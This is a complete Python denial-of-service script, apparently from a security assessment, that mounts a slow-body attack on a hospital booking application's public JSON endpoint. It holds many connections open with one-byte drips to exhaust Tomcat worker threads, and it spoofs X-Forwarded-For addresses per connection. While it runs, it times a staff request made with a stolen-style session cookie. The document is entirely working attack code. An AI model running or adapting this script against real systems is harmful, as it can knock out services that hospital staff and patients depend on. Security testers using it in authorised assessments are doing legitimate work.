#!/usr/bin/env python3
"""Slow-body attack without sign-in: opens N connections to a public JSON endpoint, sends the headers and then
one byte of body every few seconds, so each connection holds a Tomcat worker thread in a blocking read. While it
runs, times a signed-in staff request (cookie file from login.sh) every 2 seconds.
  python3 -I slowbody.py <host> <port> <connections> <seconds> [cookie-jar]"""
import socket, sys, threading, time, http.client
host, port, n, dur = sys.argv[1], int(sys.argv[2]), int(sys.argv[3]), int(sys.argv[4])
jar = sys.argv[5] if len(sys.argv) > 5 else "/tmp/sr-admin.jar"
cookie = [l.split("\t")[6].strip() for l in open(jar) if "\tMC_SESSION\t" in l][0]
socks = []
for i in range(n):
    try:
        s = socket.create_connection((host, port), timeout=10)
        s.sendall((f"POST /api/public/hospitals/PHC/bookings HTTP/1.1\r\nHost: {host}\r\nContent-Type: application/json\r\n"
                   f"X-Forwarded-For: 198.18.{i // 250}.{i % 250}\r\nContent-Length: 100000\r\n\r\n" + '{"name":"').encode())
        socks.append(s)
    except Exception as e:
        print("connect failed", i, e); break
print(f"{len(socks)} slow connections open", flush=True)
stop = time.time() + dur
def drip():
    while time.time() < stop:
        for s in list(socks):
            try: s.send(b"a")
            except Exception: socks.remove(s)
        time.sleep(5)
threading.Thread(target=drip, daemon=True).start()
while time.time() < stop:
    t = time.time()
    try:
        c = http.client.HTTPConnection(host, port, timeout=15)
        c.request("GET", "/api/auth/me", headers={"Cookie": "MC_SESSION=" + cookie}); r = c.getresponse(); r.read()
        print(f"staff request: {r.status} in {time.time() - t:.2f}s (open slow connections {len(socks)})", flush=True)
    except Exception as e:
        print(f"staff request: FAILED after {time.time() - t:.2f}s: {e}", flush=True)
    time.sleep(2)
for s in socks: s.close()
